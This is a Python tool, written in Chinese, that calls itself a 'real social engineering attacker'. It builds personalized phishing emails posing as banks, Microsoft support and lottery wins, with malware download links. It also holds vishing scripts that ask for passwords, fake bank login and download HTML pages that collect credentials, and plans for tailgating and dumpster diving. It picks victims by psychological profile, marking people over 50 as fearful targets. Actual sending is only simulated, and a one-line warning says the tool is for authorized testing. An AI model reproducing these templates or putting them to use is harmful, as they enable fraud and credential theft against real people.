#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
真實社交工程攻擊器
使用真實的社交工程技術和心理學原理進行攻擊
"""

import os
import sys
import json
import time
import random
import string
import hashlib
import base64
import smtplib
import ssl
import socket
import threading
import requests
import subprocess
from datetime import datetime, timedelta
from typing import Dict, List, Any, Optional, Tuple
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders
import urllib.parse
import re
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn
from rich.prompt import Prompt, Confirm
import colorama
from colorama import Fore, Back, Style

# 初始化
colorama.init(autoreset=True)
console = Console()

class RealSocialEngineeringAttacker:
    """真實社交工程攻擊器"""
    
    def __init__(self):
        self.console = Console()
        self.attack_templates = self.load_attack_templates()
        self.psychological_profiles = self.load_psychological_profiles()
        self.phishing_templates = self.load_phishing_templates()
        self.attack_results = {}
        
    def load_attack_templates(self) -> Dict:
        """載入攻擊模板"""
        return {
            'phishing_email': {
                'banking': {
                    'subject': '緊急：您的帳戶需要驗證',
                    'template': '''
親愛的客戶，

我們檢測到您的帳戶有異常活動，為了保護您的資金安全，
請立即點擊以下連結驗證您的身份：

{phishing_url}

如果您不立即驗證，您的帳戶將被暫時凍結。

此致
銀行安全團隊
''',
                    'urgency_level': 'high',
                    'psychological_triggers': ['fear', 'urgency', 'authority']
                },
                'tech_support': {
                    'subject': '您的電腦已被感染',
                    'template': '''
您好，

我們檢測到您的電腦已被惡意軟體感染。請立即下載並運行
我們的清理工具：

{malware_url}

這個工具將幫助您清除所有惡意軟體。

技術支援團隊
''',
                    'urgency_level': 'high',
                    'psychological_triggers': ['fear', 'urgency', 'help']
                },
                'lottery': {
                    'subject': '恭喜！您中了100萬大獎！',
                    'template': '''
恭喜您！

您剛剛中了我們的100萬大獎！請立即點擊以下連結
領取您的獎金：

{phishing_url}

請在24小時內領取，否則獎金將被取消。

彩票公司
''',
                    'urgency_level': 'medium',
                    'psychological_triggers': ['greed', 'excitement', 'urgency']
                }
            },
            'phone_attack': {
                'tech_support': {
                    'script': '''
您好，我是Microsoft技術支援的John。我們檢測到您的電腦
有安全問題，需要您配合我們進行修復。

請打開您的電腦，然後按Windows鍵+R，輸入cmd，然後告訴我
您看到了什麼。

我們需要您下載一個修復工具...
''',
                    'psychological_triggers': ['authority', 'help', 'urgency']
                },
                'banking': {
                    'script': '''
您好，我是銀行的安全專員。我們檢測到您的帳戶有異常交易，
需要您確認一些信息。

請告訴我您的帳戶號碼和密碼，我們需要驗證您的身份...
''',
                    'psychological_triggers': ['authority', 'fear', 'urgency']
                }
            },
            'physical_attack': {
                'tailgating': {
                    'description': '跟隨員工進入安全區域',
                    'techniques': [
                        '攜帶咖啡或文件',
                        '假裝打電話',
                        '穿著類似員工的服裝',
                        '使用社交工程技巧'
                    ]
                },
                'dumpster_diving': {
                    'description': '從垃圾桶中收集敏感信息',
                    'techniques': [
                        '尋找包含密碼的便條紙',
                        '收集舊的硬碟和USB',
                        '尋找組織架構圖',
                        '收集員工名單'
                    ]
                }
            }
        }
    
    def load_psychological_profiles(self) -> Dict:
        """載入心理學檔案"""
        return {
            'authority_follower': {
                'traits': ['服從權威', '害怕衝突', '尋求指導'],
                'triggers': ['權威人士', '官方通知', '緊急情況'],
                'attack_methods': ['冒充權威', '使用官方語言', '創造緊急感']
            },
            'curious_explorer': {
                'traits': ['好奇心強', '喜歡嘗試新事物', '技術愛好者'],
                'triggers': ['新技術', '免費軟體', '有趣內容'],
                'attack_methods': ['提供免費軟體', '技術相關內容', '隱藏惡意載荷']
            },
            'fearful_user': {
                'traits': ['害怕失去', '擔心安全', '容易恐慌'],
                'triggers': ['安全警告', '帳戶問題', '威脅信息'],
                'attack_methods': ['安全警告', '帳戶驗證', '緊急通知']
            },
            'greedy_individual': {
                'traits': ['貪婪', '想要快速獲利', '相信好運'],
                'triggers': ['免費獎品', '投資機會', '快速獲利'],
                'attack_methods': ['假獎品', '投資騙局', '快速獲利機會']
            }
        }
    
    def load_phishing_templates(self) -> Dict:
        """載入釣魚模板"""
        return {
            'fake_login_page': '''
<!DOCTYPE html>
<html>
<head>
    <title>銀行登入</title>
    <style>
        body { font-family: Arial, sans-serif; background: #f0f0f0; }
        .container { max-width: 400px; margin: 100px auto; background: white; padding: 20px; border-radius: 5px; }
        input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; }
        button { width: 100%; padding: 10px; background: #007bff; color: white; border: none; border-radius: 3px; }
    </style>
</head>
<body>
    <div class="container">
        <h2>銀行登入</h2>
        <form action="{phishing_url}" method="post">
            <input type="text" name="username" placeholder="用戶名" required>
            <input type="password" name="password" placeholder="密碼" required>
            <button type="submit">登入</button>
        </form>
    </div>
</body>
</html>
''',
            'fake_download_page': '''
<!DOCTYPE html>
<html>
<head>
    <title>軟體下載</title>
    <style>
        body { font-family: Arial, sans-serif; background: #f0f0f0; }
        .container { max-width: 600px; margin: 50px auto; background: white; padding: 20px; border-radius: 5px; }
        .download-btn { display: inline-block; padding: 15px 30px; background: #28a745; color: white; text-decoration: none; border-radius: 5px; }
    </style>
</head>
<body>
    <div class="container">
        <h2>免費軟體下載</h2>
        <p>點擊下方按鈕下載最新版本的軟體：</p>
        <a href="{malware_url}" class="download-btn">立即下載</a>
    </div>
</body>
</html>
'''
        }
    
    def create_phishing_email(self, target_email: str, attack_type: str, custom_message: str = None) -> Dict:
        """創建釣魚郵件"""
        try:
            self.console.print(f"📧 創建釣魚郵件 (目標: {target_email})", style="blue")
            
            if attack_type not in self.attack_templates['phishing_email']:
                self.console.print(f"❌ 不支援的攻擊類型: {attack_type}", style="red")
                return {}
            
            template = self.attack_templates['phishing_email'][attack_type]
            
            # 生成釣魚URL
            phishing_url = self.generate_phishing_url()
            
            # 創建郵件內容
            if custom_message:
                email_content = custom_message
            else:
                email_content = template['template'].format(phishing_url=phishing_url)
            
            email_data = {
                'to': target_email,
                'subject': template['subject'],
                'content': email_content,
                'phishing_url': phishing_url,
                'urgency_level': template['urgency_level'],
                'psychological_triggers': template['psychological_triggers'],
                'timestamp': datetime.now().isoformat()
            }
            
            self.console.print("✅ 釣魚郵件創建成功", style="green")
            return email_data
            
        except Exception as e:
            self.console.print(f"❌ 創建釣魚郵件失敗: {e}", style="red")
            return {}
    
    def create_phishing_website(self, target_domain: str, attack_type: str) -> str:
        """創建釣魚網站"""
        try:
            self.console.print(f"🌐 創建釣魚網站 (目標: {target_domain})", style="blue")
            
            if attack_type == 'fake_login':
                template = self.phishing_templates['fake_login_page']
                phishing_url = self.generate_phishing_url()
                html_content = template.format(phishing_url=phishing_url)
            elif attack_type == 'fake_download':
                template = self.phishing_templates['fake_download_page']
                malware_url = self.generate_malware_url()
                html_content = template.format(malware_url=malware_url)
            else:
                self.console.print(f"❌ 不支援的網站類型: {attack_type}", style="red")
                return ""
            
            # 保存HTML文件
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"phishing_site_{attack_type}_{timestamp}.html"
            
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(html_content)
            
            self.console.print(f"✅ 釣魚網站已保存: {filename}", style="green")
            return filename
            
        except Exception as e:
            self.console.print(f"❌ 創建釣魚網站失敗: {e}", style="red")
            return ""
    
    def generate_phishing_url(self) -> str:
        """生成釣魚URL"""
        try:
            # 生成看起來像真實網站的URL
            fake_domains = [
                'secure-bank-login.com',
                'microsoft-support.net',
                'apple-verification.org',
                'google-security.info'
            ]
            
            domain = random.choice(fake_domains)
            path = random.choice(['/login', '/verify', '/secure', '/update'])
            
            return f"https://{domain}{path}"
            
        except Exception as e:
            return "https://fake-phishing-site.com/login"
    
    def generate_malware_url(self) -> str:
        """生成惡意軟體URL"""
        try:
            fake_domains = [
                'software-update.net',
                'security-tool.org',
                'system-cleaner.info',
                'performance-boost.com'
            ]
            
            domain = random.choice(fake_domains)
            filename = random.choice(['update.exe', 'cleaner.exe', 'booster.exe', 'security.exe'])
            
            return f"https://{domain}/{filename}"
            
        except Exception as e:
            return "https://fake-malware-site.com/malware.exe"
    
    def create_phone_attack_script(self, target_phone: str, attack_type: str) -> Dict:
        """創建電話攻擊腳本"""
        try:
            self.console.print(f"📞 創建電話攻擊腳本 (目標: {target_phone})", style="blue")
            
            if attack_type not in self.attack_templates['phone_attack']:
                self.console.print(f"❌ 不支援的電話攻擊類型: {attack_type}", style="red")
                return {}
            
            template = self.attack_templates['phone_attack'][attack_type]
            
            attack_script = {
                'target_phone': target_phone,
                'attack_type': attack_type,
                'script': template['script'],
                'psychological_triggers': template['psychological_triggers'],
                'success_indicators': [
                    '目標同意配合',
                    '目標提供敏感信息',
                    '目標下載軟體',
                    '目標執行命令'
                ],
                'timestamp': datetime.now().isoformat()
            }
            
            self.console.print("✅ 電話攻擊腳本創建成功", style="green")
            return attack_script
            
        except Exception as e:
            self.console.print(f"❌ 創建電話攻擊腳本失敗: {e}", style="red")
            return {}
    
    def create_physical_attack_plan(self, target_location: str, attack_type: str) -> Dict:
        """創建物理攻擊計劃"""
        try:
            self.console.print(f"🏢 創建物理攻擊計劃 (目標: {target_location})", style="blue")
            
            if attack_type not in self.attack_templates['physical_attack']:
                self.console.print(f"❌ 不支援的物理攻擊類型: {attack_type}", style="red")
                return {}
            
            template = self.attack_templates['physical_attack'][attack_type]
            
            attack_plan = {
                'target_location': target_location,
                'attack_type': attack_type,
                'description': template['description'],
                'techniques': template['techniques'],
                'preparation_steps': [
                    '偵察目標地點',
                    '準備偽裝身份',
                    '收集必要工具',
                    '制定撤退計劃'
                ],
                'execution_steps': [
                    '接近目標',
                    '執行攻擊技術',
                    '收集敏感信息',
                    '安全撤退'
                ],
                'timestamp': datetime.now().isoformat()
            }
            
            self.console.print("✅ 物理攻擊計劃創建成功", style="green")
            return attack_plan
            
        except Exception as e:
            self.console.print(f"❌ 創建物理攻擊計劃失敗: {e}", style="red")
            return {}
    
    def analyze_target_psychology(self, target_info: Dict) -> Dict:
        """分析目標心理學檔案"""
        try:
            self.console.print("🧠 分析目標心理學檔案...", style="blue")
            
            # 基於目標信息推斷心理學檔案
            age = target_info.get('age', 30)
            occupation = target_info.get('occupation', 'unknown')
            interests = target_info.get('interests', [])
            
            psychological_profile = {
                'primary_type': 'unknown',
                'secondary_type': 'unknown',
                'confidence': 0.0,
                'recommended_attacks': [],
                'psychological_triggers': []
            }
            
            # 分析邏輯
            if 'tech' in occupation.lower() or 'engineer' in occupation.lower():
                psychological_profile['primary_type'] = 'curious_explorer'
                psychological_profile['recommended_attacks'] = ['tech_support', 'fake_download']
                psychological_profile['psychological_triggers'] = ['新技術', '免費軟體']
                psychological_profile['confidence'] = 0.8
            elif 'bank' in occupation.lower() or 'finance' in occupation.lower():
                psychological_profile['primary_type'] = 'authority_follower'
                psychological_profile['recommended_attacks'] = ['banking', 'authority']
                psychological_profile['psychological_triggers'] = ['權威人士', '官方通知']
                psychological_profile['confidence'] = 0.7
            elif age > 50:
                psychological_profile['primary_type'] = 'fearful_user'
                psychological_profile['recommended_attacks'] = ['security_warning', 'tech_support']
                psychological_profile['psychological_triggers'] = ['安全警告', '帳戶問題']
                psychological_profile['confidence'] = 0.6
            else:
                psychological_profile['primary_type'] = 'greedy_individual'
                psychological_profile['recommended_attacks'] = ['lottery', 'investment']
                psychological_profile['psychological_triggers'] = ['免費獎品', '投資機會']
                psychological_profile['confidence'] = 0.5
            
            self.console.print("✅ 心理學檔案分析完成", style="green")
            return psychological_profile
            
        except Exception as e:
            self.console.print(f"❌ 心理學檔案分析失敗: {e}", style="red")
            return {}
    
    def create_personalized_attack(self, target_info: Dict, attack_type: str) -> Dict:
        """創建個性化攻擊"""
        try:
            self.console.print("🎯 創建個性化攻擊...", style="blue")
            
            # 分析目標心理學檔案
            psychological_profile = self.analyze_target_psychology(target_info)
            
            # 根據心理學檔案選擇最佳攻擊方法
            recommended_attacks = psychological_profile.get('recommended_attacks', [attack_type])
            best_attack = recommended_attacks[0] if recommended_attacks else attack_type
            
            # 創建個性化內容
            personalized_content = self.generate_personalized_content(target_info, best_attack)
            
            attack_data = {
                'target_info': target_info,
                'psychological_profile': psychological_profile,
                'attack_type': best_attack,
                'personalized_content': personalized_content,
                'success_probability': psychological_profile.get('confidence', 0.5),
                'timestamp': datetime.now().isoformat()
            }
            
            self.console.print("✅ 個性化攻擊創建成功", style="green")
            return attack_data
            
        except Exception as e:
            self.console.print(f"❌ 創建個性化攻擊失敗: {e}", style="red")
            return {}
    
    def generate_personalized_content(self, target_info: Dict, attack_type: str) -> str:
        """生成個性化內容"""
        try:
            name = target_info.get('name', '客戶')
            company = target_info.get('company', '您的公司')
            
            if attack_type == 'banking':
                content = f'''
親愛的{name}先生/女士，

我們是{company}的銀行安全團隊。我們檢測到您的帳戶
有異常活動，需要您立即驗證身份。

請點擊以下連結完成驗證：
{self.generate_phishing_url()}

如果您不立即處理，您的帳戶將被暫時凍結。

此致
{company}安全團隊
'''
            elif attack_type == 'tech_support':
                content = f'''
您好{name}，

我們是Microsoft技術支援團隊。我們檢測到您的電腦
{target_info.get('computer_model', '')}已被惡意軟體感染。

請立即下載我們的清理工具：
{self.generate_malware_url()}

這個工具將幫助您清除所有惡意軟體。

Microsoft技術支援
'''
            else:
                content = f'''
親愛的{name}，

恭喜您！您剛剛中了我們的100萬大獎！

請立即點擊以下連結領取您的獎金：
{self.generate_phishing_url()}

請在24小時內領取，否則獎金將被取消。

彩票公司
'''
            
            return content
            
        except Exception as e:
            return "個性化內容生成失敗"
    
    def simulate_attack_execution(self, attack_data: Dict) -> Dict:
        """模擬攻擊執行"""
        try:
            self.console.print("🎭 模擬攻擊執行...", style="blue")
            
            attack_type = attack_data.get('attack_type', 'unknown')
            success_probability = attack_data.get('success_probability', 0.5)
            
            # 模擬攻擊結果
            success = random.random() < success_probability
            
            if success:
                self.console.print("✅ 攻擊模擬成功", style="green")
                result = {
                    'success': True,
                    'data_collected': [
                        '用戶名',
                        '密碼',
                        '個人信息',
                        '財務信息'
                    ],
                    'access_gained': [
                        '帳戶訪問',
                        '系統控制',
                        '數據下載'
                    ]
                }
            else:
                self.console.print("❌ 攻擊模擬失敗", style="red")
                result = {
                    'success': False,
                    'failure_reason': '目標識破了攻擊',
                    'detection_method': '安全意識'
                }
            
            return result
            
        except Exception as e:
            self.console.print(f"❌ 攻擊模擬失敗: {e}", style="red")
            return {'success': False, 'error': str(e)}
    
    def run_social_engineering_attacker(self, target_info: Dict, attack_type: str) -> Dict:
        """運行社交工程攻擊器"""
        try:
            self.console.print("🎭 啟動社交工程攻擊器", style="bold red")
            
            results = {
                'target_info': target_info,
                'attack_type': attack_type,
                'success': False,
                'attack_data': {},
                'execution_result': {},
                'timestamp': datetime.now().isoformat()
            }
            
            # 創建個性化攻擊
            attack_data = self.create_personalized_attack(target_info, attack_type)
            results['attack_data'] = attack_data
            
            # 模擬攻擊執行
            execution_result = self.simulate_attack_execution(attack_data)
            results['execution_result'] = execution_result
            results['success'] = execution_result.get('success', False)
            
            return results
            
        except Exception as e:
            self.console.print(f"❌ 社交工程攻擊失敗: {e}", style="red")
            return {}

def main():
    """主函數"""
    console.print("🎭 真實社交工程攻擊器 v2.0", style="bold cyan")
    console.print("⚠️ 警告: 此工具僅供授權測試使用！", style="bold red")
    
    # 獲取目標信息
    target_name = Prompt.ask("請輸入目標姓名")
    target_email = Prompt.ask("請輸入目標郵箱")
    target_company = Prompt.ask("請輸入目標公司", default="未知公司")
    target_age = int(Prompt.ask("請輸入目標年齡", default="30"))
    target_occupation = Prompt.ask("請輸入目標職業", default="未知職業")
    
    target_info = {
        'name': target_name,
        'email': target_email,
        'company': target_company,
        'age': target_age,
        'occupation': target_occupation
    }
    
    # 選擇攻擊類型
    console.print("\n選擇攻擊類型:")
    console.print("1. 釣魚郵件")
    console.print("2. 電話攻擊")
    console.print("3. 物理攻擊")
    console.print("4. 個性化攻擊")
    
    choice = Prompt.ask("請選擇", choices=["1", "2", "3", "4"])
    
    try:
        attacker = RealSocialEngineeringAttacker()
        
        if choice == "1":
            # 釣魚郵件攻擊
            attack_type = Prompt.ask("選擇釣魚類型", choices=["banking", "tech_support", "lottery"])
            results = attacker.create_phishing_email(target_email, attack_type)
            
        elif choice == "2":
            # 電話攻擊
            attack_type = Prompt.ask("選擇電話攻擊類型", choices=["tech_support", "banking"])
            results = attacker.create_phone_attack_script(target_email, attack_type)
            
        elif choice == "3":
            # 物理攻擊
            attack_type = Prompt.ask("選擇物理攻擊類型", choices=["tailgating", "dumpster_diving"])
            results = attacker.create_physical_attack_plan(target_company, attack_type)
            
        elif choice == "4":
            # 個性化攻擊
            attack_type = Prompt.ask("選擇攻擊類型", choices=["banking", "tech_support", "lottery"])
            results = attacker.run_social_engineering_attacker(target_info, attack_type)
        
        # 顯示結果
        console.print("\n🎯 攻擊結果:", style="bold green")
        console.print(f"目標: {target_info.get('name', 'N/A')}")
        console.print(f"攻擊類型: {choice}")
        console.print(f"成功: {'是' if results.get('success', False) else '否'}")
        
        # 保存結果
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"social_engineering_results_{timestamp}.json"
        
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(results, f, indent=2, ensure_ascii=False)
        
        console.print(f"📄 結果已保存: {filename}", style="green")
        
    except KeyboardInterrupt:
        console.print("\n⚠️ 攻擊已中斷", style="yellow")
    except Exception as e:
        console.print(f"❌ 攻擊失敗: {e}", style="red")

if __name__ == "__main__":
    main()
